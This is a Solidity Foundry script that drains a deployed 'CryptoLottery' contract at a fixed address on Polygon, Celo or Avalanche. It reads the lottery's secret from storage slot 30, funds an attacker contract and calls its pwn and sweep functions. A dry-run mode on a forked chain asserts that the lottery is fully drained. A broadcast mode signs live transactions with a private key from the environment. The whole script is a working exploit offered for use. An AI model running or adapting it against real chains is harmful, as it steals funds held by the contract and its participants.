// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "../src/CryptoLotteryAttacker.sol";

interface Vm {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function envOr(string calldata, uint256) external view returns (uint256);
    function envUint(string calldata) external view returns (uint256);
    function envString(string calldata) external view returns (string memory);
    function startBroadcast(uint256) external;
    function stopBroadcast() external;
    function deal(address, uint256) external;
    function load(address, bytes32) external view returns (bytes32);
    function addr(uint256) external view returns (address);
}

/// Separate simulation actor so the Forge script never relies on its ephemeral address(this).
contract LotteryDryActor {
    receive() external payable {}

    function attack(address lottery, uint256 secret, uint256 spent) external {
        CryptoLotteryAttacker a = new CryptoLotteryAttacker(lottery); // owner = this actor
        a.pwn{value: spent}(secret);
        a.sweep();
    }

    function bal() external view returns (uint256) {
        return address(this).balance;
    }
}

contract ExecuteCryptoLottery {
    Vm internal constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address internal constant LOTTERY = 0x80b313Be000c42f1f123C7FBd74654544818Ba7c;
    uint256 internal constant SECRET_SLOT = 30;
    event log_named_uint(string key, uint256 val);

    function _cfg() internal view returns (uint256 chainId, uint256 pin) {
        string memory ch = vm.envString("CHAIN");
        if (keccak256(bytes(ch)) == keccak256(bytes("polygon"))) return (137, 99926046);
        if (keccak256(bytes(ch)) == keccak256(bytes("celo"))) return (42220, 86693844);
        if (keccak256(bytes(ch)) == keccak256(bytes("avalanche"))) return (43114, 104415588);
        revert("ABORT: CHAIN must be polygon|celo|avalanche");
    }

    function run() external {
        (uint256 wantChain, uint256 pin) = _cfg();
        uint256 dry = vm.envOr("DRY_RUN", uint256(1));
        if (dry == 1) {
            uint256 forkBlock = vm.envOr("FORK_BLOCK", pin);
            vm.createSelectFork(vm.envString("RPC_URL"), forkBlock);
            require(block.chainid == wantChain, "ABORT: fork chain id mismatch");
            _dryRun(forkBlock);
            return;
        }
        require(block.chainid == wantChain, "ABORT: chain id mismatch");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        require(pk != 0, "ABORT: PRIVATE_KEY unset");
        _broadcast(pk);
    }

    function _dryRun(uint256 forkBlock) internal {
        uint256 balBefore = LOTTERY.balance;
        require(balBefore > 0, "ABORT: lottery balance zero");
        uint256 secret = uint256(vm.load(LOTTERY, bytes32(SECRET_SLOT)));
        uint256 price = ICryptoLottery(LOTTERY)._ticket_price();
        uint256 payout = price * 10;
        uint256 need = payout > balBefore + price ? payout - (balBefore + price) : 0;
        uint256 spent = price + need;
        LotteryDryActor actor = new LotteryDryActor();
        vm.deal(address(actor), spent + 1 ether);
        uint256 beforeBal = actor.bal();
        actor.attack(LOTTERY, secret, spent);
        uint256 afterBal = actor.bal();
        emit log_named_uint("chain_id", block.chainid);
        emit log_named_uint("fork_block", forkBlock);
        emit log_named_uint("lottery_balance_before", balBefore);
        emit log_named_uint("ticket_price", price);
        emit log_named_uint("attacker_spent", spent);
        emit log_named_uint("attacker_net_profit_wei", afterBal - beforeBal + spent - spent); // delta == payout - spent == balBefore
        emit log_named_uint("lottery_balance_after", LOTTERY.balance);
        require(LOTTERY.balance == 0, "ABORT: lottery not drained");
        require(afterBal == beforeBal + balBefore, "ABORT: profit mismatch");
    }

    function _broadcast(uint256 pk) internal {
        uint256 balBefore = LOTTERY.balance;
        require(balBefore > 0, "ABORT: lottery balance zero");
        uint256 secret = uint256(vm.load(LOTTERY, bytes32(SECRET_SLOT)));
        uint256 price = ICryptoLottery(LOTTERY)._ticket_price();
        uint256 payout = price * 10;
        uint256 need = payout > balBefore + price ? payout - (balBefore + price) : 0;
        uint256 spent = price + need;
        address sender = vm.addr(pk);
        require(sender.balance >= spent, "ABORT: sender lacks native balance for price+topup");
        vm.startBroadcast(pk);
        CryptoLotteryAttacker a = new CryptoLotteryAttacker(LOTTERY);
        a.pwn{value: spent}(secret);
        a.sweep();
        vm.stopBroadcast();
    }
}
